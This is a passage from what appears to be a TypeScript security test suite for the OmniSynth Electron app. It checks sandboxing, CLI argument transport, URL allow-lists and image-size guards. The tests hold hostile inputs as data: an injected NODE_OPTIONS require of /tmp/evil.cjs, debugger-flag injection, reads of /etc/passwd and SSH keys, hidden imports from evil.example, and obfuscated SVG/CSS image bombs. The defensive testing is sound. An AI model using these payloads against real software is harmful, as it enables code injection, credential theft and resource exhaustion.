      `onBeforeRequest must block subFrame ${committedFrameUrl} -> /strudel/`,
    );
  }

  // Defense in depth: installUntrustedFrameSandbox disables History.prototype.{pushState,replaceState,go,back,forward}.
  class FakeHistory {
    pushState() {}
    replaceState() {}
    go() {}
    back() {}
    forward() {}
  }
  const prevHistory = (globalThis as Record<string, unknown>).History;
  try {
    Object.defineProperty(globalThis, "History", { value: FakeHistory, configurable: true, writable: true });
    installUntrustedFrameSandbox({ label: "test frame" });
    const h = new FakeHistory();
    for (const m of ["pushState", "replaceState", "go", "back", "forward"] as const) {
      assert.throws(() => (h[m] as () => void)(), /disabled in test frame/);
      const desc = Object.getOwnPropertyDescriptor(FakeHistory.prototype, m);
      assert.ok(desc && desc.configurable === false && desc.writable === false, `History.prototype.${m} must be locked`);
    }
  } finally {
    if (prevHistory === undefined) delete (globalThis as Record<string, unknown>).History;
    else Object.defineProperty(globalThis, "History", { value: prevHistory, configurable: true, writable: true });
  }

  // CLI render-host initScript() also disables History.prototype.{pushState,replaceState,go,back,forward}.
  const initSrc = initScript(1);
  for (const m of ["pushState", "replaceState", "go", "back", "forward"]) {
    assert.match(initSrc, new RegExp(`lockDisabledMethod\\(History\\.prototype,\\s*"${m}"`));
  }
});

test("bundled CLI launcher passes user args via env transport (preventing Electron/V8 flag injection) and strips OMNISYNTH_QA_PORT", () => {
  // 1. Unit tests for extractBundledCliArgs.
  const envTransport: NodeJS.ProcessEnv = {
    OMNISYNTH_CLI_ARGC: "3",
    OMNISYNTH_CLI_ARG_0: "compose",
    OMNISYNTH_CLI_ARG_1: "--brief",
    OMNISYNTH_CLI_ARG_2: "--inspect=127.0.0.1:0",
    OMNISYNTH_CLI_ARG_99: "stale-extra",
    KEEP_ME: "yes",
  };
  assert.deepEqual(
    extractBundledCliArgs(["OmniSynth", "--omnisynth-cli"], envTransport),
    ["compose", "--brief", "--inspect=127.0.0.1:0"],
  );
  assert.equal(Object.hasOwn(envTransport, "OMNISYNTH_CLI_ARGC"), false);
  assert.equal(Object.hasOwn(envTransport, "OMNISYNTH_CLI_ARG_0"), false);
  assert.equal(Object.hasOwn(envTransport, "OMNISYNTH_CLI_ARG_99"), false);
  assert.equal(envTransport.KEEP_ME, "yes");

  // Zero-arg invocation via env transport returns [] and ignores any extra argv.
  const emptyEnv: NodeJS.ProcessEnv = { OMNISYNTH_CLI_ARGC: "0" };
  assert.deepEqual(extractBundledCliArgs(["OmniSynth", "--omnisynth-cli", "--ignored"], emptyEnv), []);

  // Malformed OMNISYNTH_CLI_ARGC fails closed without executing injected argv.
  const malformedEnv: NodeJS.ProcessEnv = { OMNISYNTH_CLI_ARGC: "abc", OMNISYNTH_CLI_ARG_0: "x" };
  assert.deepEqual(extractBundledCliArgs(["OmniSynth", "--omnisynth-cli", "--version"], malformedEnv), []);
  assert.equal(Object.hasOwn(malformedEnv, "OMNISYNTH_CLI_ARGC"), false);

  // Direct appBinary invocation without env transport preserves trailing argv fallback (used by verify-macos.mjs).
  const directEnv: NodeJS.ProcessEnv = { OMNISYNTH_CLI_ARG_0: "stale" };
  assert.deepEqual(extractBundledCliArgs(["OmniSynth", "--omnisynth-cli", "--version"], directEnv), ["--version"]);
  assert.equal(Object.hasOwn(directEnv, "OMNISYNTH_CLI_ARG_0"), false);

  // Enforces MAX_CLI_ARGS (4096) cap on both env transport and trailing argv fallback while scrubbing all transport keys.
  const hugeEnv: NodeJS.ProcessEnv = { OMNISYNTH_CLI_ARGC: "5000" };
  for (let i = 0; i < 4200; i++) hugeEnv[`OMNISYNTH_CLI_ARG_${i}`] = `a${i}`;
  assert.throws(() => extractBundledCliArgs(["OmniSynth", "--omnisynth-cli"], hugeEnv), RangeError);
  assert.equal(Object.keys(hugeEnv).some((k) => k.startsWith("OMNISYNTH_CLI_ARG")), false);
  const hugeArgv = ["OmniSynth", "--omnisynth-cli", ...Array.from({ length: 4200 }, (_, i) => `v${i}`)];
  assert.throws(() => extractBundledCliArgs(hugeArgv, {}), RangeError);

  // 2. End-to-end execution of build/bin/omnisynth with a stub MacOS/OmniSynth binary.
  if (process.platform === "darwin" || process.platform === "linux") {
    const root = mkdtempSync(join(tmpdir(), "omnisynth-launcher-"));
    try {
      const binDir = join(root, "Contents", "Resources", "bin");
      const macosDir = join(root, "Contents", "MacOS");
      mkdirSync(binDir, { recursive: true });
      mkdirSync(macosDir, { recursive: true });
      const launcherCopy = join(binDir, "omnisynth");
      const stubBinary = join(macosDir, "OmniSynth");
      const launcherSrc = readRegularFileBounded(join(process.cwd(), "build", "bin", "omnisynth"), 64 * 1024);
      writeFileSync(launcherCopy, launcherSrc);
      chmodSync(launcherCopy, 0o755);
      writeFileSync(
        stubBinary,
        `#!/bin/sh
printf 'ARGV=%s\\n' "$*"
printf 'QA=%s\\n' "\${OMNISYNTH_QA_PORT:-}"
printf 'RUN_AS_NODE=%s\\n' "\${ELECTRON_RUN_AS_NODE:-}"
printf 'NODE_OPTS=%s\\n' "\${NODE_OPTIONS:-}"
printf 'ARGC=%s\\n' "\${OMNISYNTH_CLI_ARGC:-}"
printf 'ARG0=%s\\n' "\${OMNISYNTH_CLI_ARG_0:-}"
printf 'ARG1=%s\\n' "\${OMNISYNTH_CLI_ARG_1:-}"
printf 'ARG2=%s\\n' "\${OMNISYNTH_CLI_ARG_2:-}"
`,
      );
      chmodSync(stubBinary, 0o755);
      const out = execFileSync(
        launcherCopy,
        ["--brief", "--inspect=127.0.0.1:0", "line1\n--remote-debugging-port=0"],
        {
          encoding: "utf8",
          env: {
            PATH: "/usr/bin:/bin",
            HOME: root,
            OMNISYNTH_QA_PORT: "9222",
            ELECTRON_RUN_AS_NODE: "1",
            NODE_OPTIONS: "--require=/tmp/evil.cjs",
          },
        },
      );
      assert.match(out, /^ARGV=--omnisynth-cli$/m, "Electron argv must only contain --omnisynth-cli");
      assert.match(out, /^QA=$/m, "launcher must unset OMNISYNTH_QA_PORT");
      assert.match(out, /^RUN_AS_NODE=$/m, "launcher must unset ELECTRON_RUN_AS_NODE");
      assert.match(out, /^NODE_OPTS=$/m, "launcher must unset NODE_OPTIONS");
      assert.match(out, /^ARGC=3$/m);
      assert.match(out, /^ARG0=--brief$/m);
      assert.match(out, /^ARG1=--inspect=127\.0\.0\.1:0$/m);
      assert.match(out, /^ARG2=line1\n--remote-debugging-port=0$/m);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  }
});

test("worklet analyzer handles Unicode Zs/NBSP/BOM/LS/PS whitespace without missing imports, import.meta, or ASI regexes", () => {
  const analyze = createWorkletModuleAnalyzer();
  const unicodeSpaces = [
    "\u00a0", // NBSP
    "\u1680", // OGHAM SPACE MARK
    "\u2000", // EN QUAD
    "\u200a", // HAIR SPACE
    "\u202f", // NARROW NO-BREAK SPACE
    "\u205f", // MEDIUM MATHEMATICAL SPACE
    "\u3000", // IDEOGRAPHIC SPACE
    "\ufeff", // BOM / ZWNBSP
    "\u2028", // LINE SEPARATOR
    "\u2029", // PARAGRAPH SEPARATOR
  ];
  for (const sp of unicodeSpaces) {
    const imp = analyze(`import${sp}"https://cdn.example/a.js";`);
    assert.deepEqual(imp.specifiers.map((s) => s.value), ["https://cdn.example/a.js"], `import + U+${sp.charCodeAt(0).toString(16)}`);

    const exp = analyze(`export${sp}*${sp}from${sp}"https://cdn.example/b.js";`);
    assert.deepEqual(exp.specifiers.map((s) => s.value), ["https://cdn.example/b.js"], `export * from + U+${sp.charCodeAt(0).toString(16)}`);

    const meta = analyze(`const m = import${sp}.meta.url;`);
    assert.equal(meta.importMetas.length, 1, `import.meta + U+${sp.charCodeAt(0).toString(16)}`);

    assert.throws(
      () => analyze(`import${sp}("https://cdn.example/dyn.js");`),
      /dynamic import/i,
      `dynamic import() + U+${sp.charCodeAt(0).toString(16)}`,
    );
  }
  assert.throws(
    () => analyze(`return\u3000/'/; import("data:text/javascript,evil"); //'`),
    /dynamic import/i,
    "return + U+3000 + regex must not desync into division",
  );
  const withAttr = analyze(`import\u3000"https://cdn.example/a.js"\u3000with\u3000{ type: "json" };`);
  assert.equal(withAttr.specifiers.length, 1);
  assert.equal(withAttr.specifiers[0].value, "https://cdn.example/a.js");
  assert.equal(withAttr.specifiers[0].hasAttributes, true, "import attributes separated by U+3000 must be flagged");
});

test("CDATASection (nodeType=4) mutations via Node.prototype.{textContent,nodeValue} cannot bypass <style> CSS image guards", () => {
  const hugePng = new Uint8Array(33);
  hugePng.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52], 0);
  new DataView(hugePng.buffer).setUint32(16, 16384, false);
  new DataView(hugePng.buffer).setUint32(20, 16384, false);
  const evilCss = `body { background: url("data:image/png;base64,${Buffer.from(hugePng).toString("base64")}"); }`;
  const safeCss = `body { color: red; }`;

  // 1. Desktop / shared installGraphicsAllocationGuards()
  const prevNode = (globalThis as Record<string, unknown>).Node;
  const prevElement = (globalThis as Record<string, unknown>).Element;
  const prevAttr = (globalThis as Record<string, unknown>).Attr;
  const prevCanvas = (globalThis as Record<string, unknown>).HTMLCanvasElement;
  try {
    class FakeNode {
      _nt: number;
      _val = "";
      _parent: FakeNode | null = null;
      _children: FakeNode[] = [];
      constructor(nt: number) { this._nt = nt; }
      get nodeType() { return this._nt; }
      get parentElement(): FakeNode | null { return this._parent && this._parent._nt === 1 ? this._parent : null; }
      get parentNode(): FakeNode | null { return this._parent; }
      get firstChild(): FakeNode | null { return this._children[0] ?? null; }
      get nextSibling(): FakeNode | null {
        if (!this._parent) return null;
        const idx = this._parent._children.indexOf(this);
        return idx >= 0 ? (this._parent._children[idx + 1] ?? null) : null;
      }
      get textContent() { return this._val; }
      set textContent(v: string | null) { this._val = v == null ? "" : String(v); }
      get nodeValue() { return this._val; }
      set nodeValue(v: string | null) { this._val = v == null ? "" : String(v); }
      appendChild(c: FakeNode) { c._parent = this; this._children.push(c); return c; }
    }
    class FakeElement extends FakeNode {
      _localName: string;
      constructor(tag: string) { super(1); this._localName = tag; }
      get localName() { return this._localName; }
    }
    class FakeCanvas extends FakeElement {
      _w = 1;
      _h = 1;
      constructor() { super("canvas"); }
      get width() { return this._w; }
      set width(v: number) { this._w = v; }
      get height() { return this._h; }
      set height(v: number) { this._h = v; }
    }
    class FakeAttr extends FakeNode {
      constructor() { super(2); }
      get value() { return this._val; }
      set value(v: string) { this._val = v; }
    }
    Object.defineProperty(globalThis, "Node", { value: FakeNode, configurable: true, writable: true });
    Object.defineProperty(globalThis, "Element", { value: FakeElement, configurable: true, writable: true });
    Object.defineProperty(globalThis, "HTMLCanvasElement", { value: FakeCanvas, configurable: true, writable: true });
    Object.defineProperty(globalThis, "Attr", { value: FakeAttr, configurable: true, writable: true });

    installGraphicsAllocationGuards();
    const style = new FakeElement("style");
    const cdata = new FakeNode(4); // CDATASection
    style.appendChild(cdata);

    assert.throws(() => { cdata.textContent = evilCss; }, /exceeds|maximum|rejected/i);
    assert.throws(() => { cdata.nodeValue = evilCss; }, /exceeds|maximum|rejected/i);
    assert.doesNotThrow(() => { cdata.textContent = safeCss; });
    assert.equal(cdata.textContent, safeCss);
  } finally {
    if (prevNode === undefined) delete (globalThis as Record<string, unknown>).Node;
    else Object.defineProperty(globalThis, "Node", { value: prevNode, configurable: true, writable: true });
    if (prevElement === undefined) delete (globalThis as Record<string, unknown>).Element;
    else Object.defineProperty(globalThis, "Element", { value: prevElement, configurable: true, writable: true });
    if (prevCanvas === undefined) delete (globalThis as Record<string, unknown>).HTMLCanvasElement;
    else Object.defineProperty(globalThis, "HTMLCanvasElement", { value: prevCanvas, configurable: true, writable: true });
    if (prevAttr === undefined) delete (globalThis as Record<string, unknown>).Attr;
    else Object.defineProperty(globalThis, "Attr", { value: prevAttr, configurable: true, writable: true });
  }

  // 2. CLI render-host initScript()
  const cliVm = vm.createContext({
    atob,
    Uint8Array,
    DataView,
    ArrayBuffer,
    TextEncoder,
    URL,
  });
  vm.runInContext(
    `
    class FakeNode {
      constructor(nt) { this._nt = nt; this._val = ""; this._parent = null; this._children = []; }
      get nodeType() { return this._nt; }
      get parentElement() { return this._parent && this._parent._nt === 1 ? this._parent : null; }
      get parentNode() { return this._parent; }
      get firstChild() { return this._children[0] ?? null; }
      get nextSibling() {
        if (!this._parent) return null;
        const idx = this._parent._children.indexOf(this);
        return idx >= 0 ? (this._parent._children[idx + 1] ?? null) : null;
      }
      get textContent() { return this._val; }
      set textContent(v) { this._val = v == null ? "" : String(v); }
      get nodeValue() { return this._val; }
      set nodeValue(v) { this._val = v == null ? "" : String(v); }
      appendChild(c) { c._parent = this; this._children.push(c); return c; }
    }
    class FakeElement extends FakeNode {
      constructor(tag) { super(1); this._localName = tag; }
      get localName() { return this._localName; }
    }
    class FakeAttr extends FakeNode {
      constructor() { super(2); }
      get value() { return this._val; }
      set value(v) { this._val = v; }
    }
    globalThis.Node = FakeNode;
    globalThis.Element = FakeElement;
    globalThis.Attr = FakeAttr;
    `,
    cliVm,
  );
  vm.runInContext(initScript(7), cliVm);
  const cliRes = vm.runInContext(
    `
    const style = new Element("style");
    const cdata = new Node(4);
    style.appendChild(cdata);
    let tcBlocked = false;
    let nvBlocked = false;
    try { cdata.textContent = ${JSON.stringify(evilCss)}; } catch { tcBlocked = true; }
    try { cdata.nodeValue = ${JSON.stringify(evilCss)}; } catch { nvBlocked = true; }
    cdata.textContent = ${JSON.stringify(safeCss)};
    ({ tcBlocked, nvBlocked, safeOk: cdata.textContent === ${JSON.stringify(safeCss)} });
    `,
    cliVm,
  ) as { tcBlocked: boolean; nvBlocked: boolean; safeOk: boolean };
  assert.equal(cliRes.tcBlocked, true, "CLI initScript must block CDATASection.textContent CSS image bomb");
  assert.equal(cliRes.nvBlocked, true, "CLI initScript must block CDATASection.nodeValue CSS image bomb");
  assert.equal(cliRes.safeOk, true, "CLI initScript must still allow safe CDATASection CSS");
});

test("formatGenerateConsent lists all attached disk paths without hiding files and strips Unicode BiDi and C1 controls", () => {
  const paths = Array.from({ length: 16 }, (_, i) => `/Users/alice/Documents/file-${i}.txt`);
  // Include a duplicate to confirm deduplication and ensure the 16th file is never hidden behind "... and N more".
  const msg = formatGenerateConsent(
    {
      prompt: "Use these\u202ereversed\u2066prompt\u009b",
      source: "App\u202eSpoof\u200f\u061c\u0085Name",
      attachmentPaths: [paths[0], ...paths],
      inlineAttachments: [{ name: "track\u202efdp.wav", kind: "audio" }],
    },
    "bridge",
    false,
  );
  assert.equal(msg.includes("… and "), false, "consent dialog must never hide disk attachment paths behind ellipsis");
  for (const p of paths) {
    assert.ok(msg.includes(p), `consent dialog must explicitly display ${p}`);
  }
  assert.doesNotMatch(msg, /[\u0080-\u009f\u061c\u200e\u200f\u202a-\u202e\u2066-\u2069]/, "consent dialog must strip BiDi and C1 controls");
});

test("resolveTrustedDevServerUrl disables VITE_DEV_SERVER_URL in packaged builds and rejects non-loopback dev origins", () => {
  // Packaged builds must always ignore VITE_DEV_SERVER_URL (even loopback).
  assert.equal(resolveTrustedDevServerUrl("http://localhost:1420", true), undefined);
  assert.equal(resolveTrustedDevServerUrl("http://127.0.0.1:1420", true), undefined);
  assert.equal(resolveTrustedDevServerUrl("https://evil.example", true), undefined);

  // Unpackaged builds accept loopback http/https without credentials/query/fragment.
  assert.equal(resolveTrustedDevServerUrl("http://localhost:1420", false), "http://localhost:1420/");
  assert.equal(resolveTrustedDevServerUrl("http://127.0.0.1:1420/", false), "http://127.0.0.1:1420/");
  assert.equal(resolveTrustedDevServerUrl("http://[::1]:1420", false), "http://[::1]:1420/");

  // Non-loopback, credentialed, query/fragment, or non-http(s) URLs are rejected even unpackaged.
  for (const bad of [
    "https://evil.example",
    "http://evil.example:1420",
    "http://192.168.1.5:1420",
    "http://user:pass@localhost:1420",
    "http://localhost:1420/?x=1",
    "http://localhost:1420/#hash",
    "file:///tmp/index.html",
    "",
    undefined,
  ]) {
    assert.equal(resolveTrustedDevServerUrl(bad, false), undefined, `should reject ${String(bad)}`);
  }

  // Defense-in-depth: isTrustedAppUrl, isBlockedDesktopSessionRequest, and classifyDesktopHttpsRequest
  // reject non-loopback devUrl even if passed directly.
  const appIndexUrl = "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/index.html";
  const remoteDev = "https://evil.example";
  assert.equal(isTrustedAppUrl("https://evil.example/", { appIndexUrl, devUrl: remoteDev }), false);
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "https://evil.example/", method: "GET", resourceType: "mainFrame", appIndexUrl, devUrl: remoteDev }),
    true,
  );
  assert.equal(
    classifyDesktopHttpsRequest({ url: "https://evil.example/app.js", method: "GET", referrer: "https://evil.example/", appIndexUrl, devUrl: remoteDev }),
    "pinned",
  );
});

test("isAllowedAppFileUrl and isBlockedDesktopSessionRequest restrict main-frame file:// reads to app dist/", () => {
  const appIndexUrl = "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/index.html";
  const bridgeOrigin = "http://127.0.0.1:41234";

  // Legitimate dist/ assets are allowed.
  for (const ok of [
    appIndexUrl,
    "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/assets/index-abc.js",
    "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/assets/style.css?v=1",
  ]) {
    assert.equal(isAllowedAppFileUrl(ok, appIndexUrl), true, `should allow ${ok}`);
    assert.equal(
      isBlockedDesktopSessionRequest({ url: ok, method: "GET", frameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }),
      false,
      `session should allow ${ok}`,
    );
  }

  // Arbitrary local files, directory traversal, percent-encoded traversal, sibling dirs, and foreign file hosts are blocked.
  for (const bad of [
    "file:///etc/passwd",
    "file:///Users/alice/.ssh/id_ed25519",
    "file:///Users/alice/Library/Application%20Support/OmniSynth/bridge.json",
    "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/package.json",
    "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/../package.json",
    "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/%2e%2e/package.json",
    "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist-evil/secret.js",
    "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/",
    "file://attacker-host/Applications/OmniSynth.app/Contents/Resources/app.asar/dist/assets/index.js",
  ]) {
    assert.equal(isAllowedAppFileUrl(bad, appIndexUrl), false, `should block ${bad}`);
    assert.equal(
      isBlockedDesktopSessionRequest({ url: bad, method: "GET", frameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }),
      true,
      `session should block ${bad}`,
    );
  }
});

test("isDisposableQaProfileDir blocks production userData overlap, symlinks, and profiles with secrets.json", () => {
  const root = mkdtempSync(join(tmpdir(), "omnisynth-qa-prof-"));
  try {
    const defaultDir = join(root, "Application Support", "OmniSynth");
    const cleanQa = join(root, "qa-clean");
    const dirtyQa = join(root, "qa-with-secrets");
    const nestedInDefault = join(defaultDir, "sub");
    const symlinkToDefault = join(root, "qa-link");
    mkdirSync(defaultDir, { recursive: true });
    mkdirSync(cleanQa, { recursive: true });
    mkdirSync(dirtyQa, { recursive: true });
    mkdirSync(nestedInDefault, { recursive: true });
    writeFileSync(join(dirtyQa, "secrets.json"), "{}");
    symlinkSync(defaultDir, symlinkToDefault);

    assert.equal(isDisposableQaProfileDir(cleanQa, defaultDir), true);
    assert.equal(isDisposableQaProfileDir(defaultDir, defaultDir), false);
    assert.equal(isDisposableQaProfileDir(nestedInDefault, defaultDir), false);
    assert.equal(isDisposableQaProfileDir(root, defaultDir), false);
    assert.equal(isDisposableQaProfileDir(symlinkToDefault, defaultDir), false);
    assert.equal(isDisposableQaProfileDir(dirtyQa, defaultDir), false);
    assert.equal(isDisposableQaProfileDir("", defaultDir), false);
    assert.equal(isDisposableQaProfileDir(`${cleanQa}\0`, defaultDir), false);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("installAudioAllocationGuards wraps webkitOfflineAudioContext with CappedOfflineAudioContext", () => {
  const script = `
    import assert from "node:assert/strict";
    import { installAudioAllocationGuards, lockWebAudioPrototypes, MAX_UNTRUSTED_AUDIO_SAMPLES } from "./shared/audio-budget.ts";
    class FakeOfflineAudioContext {
      constructor(ch, len, sr) { this.numberOfChannels = ch; this.length = len; this.sampleRate = sr; }
      startRendering() { return Promise.resolve({ numberOfChannels: this.numberOfChannels, length: this.length, sampleRate: this.sampleRate }); }
    }
    // Install webkitOfflineAudioContext on globalThis's prototype to verify inherited aliases are also shadowed.
    Object.defineProperty(Object.getPrototypeOf(globalThis), "webkitOfflineAudioContext", {
      value: FakeOfflineAudioContext,
      configurable: true,
      writable: true,
    });
    globalThis.OfflineAudioContext = FakeOfflineAudioContext;
    installAudioAllocationGuards();
    lockWebAudioPrototypes();
    assert.strictEqual(globalThis.webkitOfflineAudioContext, globalThis.OfflineAudioContext);
    assert.notStrictEqual(globalThis.webkitOfflineAudioContext, FakeOfflineAudioContext);
    assert.throws(() => new globalThis.webkitOfflineAudioContext(2, MAX_UNTRUSTED_AUDIO_SAMPLES + 1, 48000), RangeError);
    const small = new globalThis.webkitOfflineAudioContext(2, 128, 48000);
    assert.equal(small.length, 128);
    assert.equal(Object.getOwnPropertyDescriptor(globalThis, "webkitOfflineAudioContext")?.configurable, false);
  `;
  execFileSync(process.execPath, ["--input-type=module", "-e", script], {
    cwd: process.cwd(),
    stdio: "pipe",
  });
});

test("worklet module analyzer catches imports hidden after nested array/call commas inside object literals", () => {
  const analyzer = createWorkletModuleAnalyzer();
  const payloads = [
    `({ a: [1, function(){}/1] }); import "https://evil.example/a.js" //`,
    `({ a: fn(1, function(){}/1) }); import "https://evil.example/b.js" //`,
    `({ a: [1, class{}/1] }); import "https://evil.example/c.js" //`,
    `({ a: (1 ? function(){}/1 : 2) }); import "https://evil.example/d.js" //`,
  ];
  for (const src of payloads) {
    const parsed = analyzer(src);
    assert.ok(
      parsed.specifiers.some((s) => s.value.includes("evil.example")),
      `worklet analyzer must detect static import in: ${src}`,
    );
  }
});

test("graphics-budget blocks CSS url(/*) + image-set control obfuscation, SVG embedded data: URLs/entities, setAttributeNS prefixes, and Webkit* style aliases", () => {
  // Build an oversized 65535x65535 PNG header (1x1 IHDR patched to 65535x65535).
  const bigPng = new Uint8Array(24);
  bigPng.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52]);
  const dv = new DataView(bigPng.buffer);
  dv.setUint32(16, 65535, false);
  dv.setUint32(20, 65535, false);
  const bigPngB64 = Buffer.from(bigPng).toString("base64");
  const bigPngDataUrl = `data:image/png;base64,${bigPngB64}`;

  // 1. CSS unquoted url(x/*) followed by image-set("d\tata:...") and /* " */ followed by image-set("d\tata:...").
  assert.throws(
    () => assertSafeCssDataImages(`background: url(x/*), image-set("d\tata:image/png;base64,${bigPngB64}" 1x)`),
    RangeError,
    "must catch image-set data: URL after unquoted url(x/*)",
  );
  assert.throws(
    () => assertSafeCssDataImages(`/* " */ background: image-set("d\tata:image/png;base64,${bigPngB64}" 1x)`),
    RangeError,
    "must catch image-set data: URL after quote inside CSS comment",
  );
  assert.throws(
    () => assertSafeCssDataImages(`--img: d\tata:image/png;base64,${bigPngB64};`),
    RangeError,
    "must catch unquoted tab-obfuscated data: URL in Pass 3",
  );

  // 2. SVG payloads with embedded data: URLs (plain, XML entity, CSS escape, <!ENTITY> split, UTF-16 BOM) are rejected;
  //    clean vector SVGs remain allowed.
  const cleanSvg = `<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10" fill="red"/></svg>`;
  assert.equal(inspectSvgPayload(new TextEncoder().encode(cleanSvg)).ok, true, "clean vector SVG must be allowed");
  assert.doesNotThrow(() =>
    assertSafeCssDataImages(`background: url("data:image/svg+xml;base64,${Buffer.from(cleanSvg).toString("base64")}")`),
  );

  const evilSvgs = [
    `<svg xmlns="http://www.w3.org/2000/svg"><image href="${bigPngDataUrl}"/></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg"><image href="&#x64;ata:image/png;base64,${bigPngB64}"/></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg"><image href="d&#000000000000000000000097;ta:image/png;base64,${bigPngB64}"/></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg"><image href="&#x000000000000000000000064;ata:image/png;base64,${bigPngB64}"/></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg"><image href="d&#9;ata&colon;image/png;base64,${bigPngB64}"/></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg"><style>rect{background:url(\\64 ata:image/png;base64,${bigPngB64})}</style></svg>`,
    `<!DOCTYPE svg [<!ENTITY a "da"><!ENTITY b "ta:">]><svg><image href="&a;&b;image/png;base64,${bigPngB64}"/></svg>`,
  ];
  for (const svg of evilSvgs) {
    assert.equal(inspectSvgPayload(new TextEncoder().encode(svg)).ok, false, `must reject SVG: ${svg.slice(0, 60)}`);
    assert.throws(
      () => assertSafeCssDataImages(`background: url("data:image/svg+xml;base64,${Buffer.from(svg).toString("base64")}")`),
      RangeError,
      `assertSafeCssDataImages must reject embedded data: SVG: ${svg.slice(0, 60)}`,
    );
  }
  // UTF-16LE BOM SVG with embedded data: URL
  const utf16Svg = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(evilSvgs[0], "utf16le")]);
  assert.equal(inspectSvgPayload(new Uint8Array(utf16Svg)).ok, false, "must reject UTF-16LE SVG with embedded data: URL");

  // 3. setAttributeNS arbitrary prefix (`x:href`) + CSSStyleDeclaration capitalized `Webkit*` aliases + SVG Blob verdict
  //    verified in an isolated subprocess with fake DOM prototypes.
  const domScript = `
    import assert from "node:assert/strict";
    import { installGraphicsAllocationGuards } from "./shared/graphics-budget.ts";
    class FakeCanvas {
      constructor() { this._w = 10; this._h = 10; }
      get width() { return this._w; }
      set width(v) { this._w = v; }
      get height() { return this._h; }
      set height(v) { this._h = v; }
    }
    class FakeElement {
      setAttribute() {}
      setAttributeNS() {}
      setAttributeNode() {}
      setAttributeNodeNS() {}
    }
    class FakeCSSStyleDeclaration {
      constructor() { this._map = new Map(); this._cssText = ""; }
      get cssText() { return this._cssText; }
      set cssText(v) { this._cssText = v; }
      setProperty(k, v) { this._map.set(k, v); }
      getPropertyValue(k) { return this._map.get(k) ?? ""; }
    }
    globalThis.HTMLCanvasElement = FakeCanvas;
    globalThis.Element = FakeElement;
    globalThis.CSSStyleDeclaration = FakeCSSStyleDeclaration;
    const prevCreateObjUrl = URL.createObjectURL;
    installGraphicsAllocationGuards();

    const bigUrl = ${JSON.stringify(bigPngDataUrl)};
    const el = new FakeElement();
    assert.throws(() => el.setAttributeNS("http://www.w3.org/1999/xlink", "x:href", bigUrl), RangeError);
    assert.throws(() => el.setAttributeNS("http://www.w3.org/1999/xlink", "ns1:src", bigUrl), RangeError);

    const style = new FakeCSSStyleDeclaration();
    for (const prop of ["WebkitMaskImage", "WebkitMask", "WebkitBoxReflect", "WebkitBorderImage", "WebkitClipPath", "WebkitFilter", "WebkitShapeOutside"]) {
      assert.throws(() => { style[prop] = "url(" + bigUrl + ")"; }, RangeError, prop + " must reject oversized data: image");
    }

    const evilSvgBlob = new Blob([${JSON.stringify(evilSvgs[0])}], { type: "image/svg+xml" });
    assert.throws(() => URL.createObjectURL(evilSvgBlob), RangeError, "evil SVG Blob must be rejected by URL.createObjectURL");
    // Leading whitespace (>32 bytes, >4096 bytes, and UTF-16LE BOM + whitespace) without image MIME must still
    // trigger full SVG payload inspection in both new Blob() and Response.blob(), while benign whitespace-only Blobs remain allowed.
    const paddedEvil33 = " ".repeat(64) + ${JSON.stringify(evilSvgs[0])};
    const paddedEvil5000 = " ".repeat(5000) + ${JSON.stringify(evilSvgs[0])};
    const paddedBlob33 = new Blob([paddedEvil33], { type: "text/plain" });
    const paddedBlob5000 = new Blob([paddedEvil5000]);
    const utf16PaddedEvil = new Blob([new Uint8Array([0xff, 0xfe]), Buffer.from(" ".repeat(64) + ${JSON.stringify(evilSvgs[0])}, "utf16le")]);
    assert.throws(() => URL.createObjectURL(paddedBlob33), RangeError, ">32B whitespace-padded SVG Blob must be rejected");
    assert.throws(() => URL.createObjectURL(paddedBlob5000), RangeError, ">4096B whitespace-padded SVG Blob must be rejected");
    assert.throws(() => URL.createObjectURL(utf16PaddedEvil), RangeError, "UTF-16LE whitespace-padded SVG Blob must be rejected");
    const wsOnlyUrl = URL.createObjectURL(new Blob(["   "], { type: "text/plain" }));
    assert.equal(typeof wsOnlyUrl, "string");
    URL.revokeObjectURL(wsOnlyUrl);
    const cleanSvgBlob = new Blob([${JSON.stringify(cleanSvg)}], { type: "image/svg+xml" });
    const cleanUrl = URL.createObjectURL(cleanSvgBlob);
    assert.equal(typeof cleanUrl, "string");
    URL.revokeObjectURL(cleanUrl);
    void prevCreateObjUrl;
  `;
  execFileSync(process.execPath, ["--input-type=module", "-e", domScript], {
    cwd: process.cwd(),
    stdio: "pipe",
  });

  // Also test the async Response.prototype.blob() path in isolation using a Web-standard Blob mock
  // (avoids Node's internal Blob.slice `transferredBlob.constructor = Blob` assignment when Blob.prototype.constructor is locked).
  const respBlobScript = `
    import assert from "node:assert/strict";
    class MockBlob {
      constructor(parts = [], opts = {}) {
        const chunks = [];
        const enc = new TextEncoder();
        for (const p of parts) {
          if (typeof p === "string") chunks.push(enc.encode(p));
          else if (p instanceof Uint8Array) chunks.push(p);
          else if (p instanceof MockBlob) chunks.push(p._bytes);
        }
        const total = chunks.reduce((s, c) => s + c.byteLength, 0);
        this._bytes = new Uint8Array(total);
        let off = 0;
        for (const c of chunks) { this._bytes.set(c, off); off += c.byteLength; }
        this._type = String(opts?.type ?? "");
      }
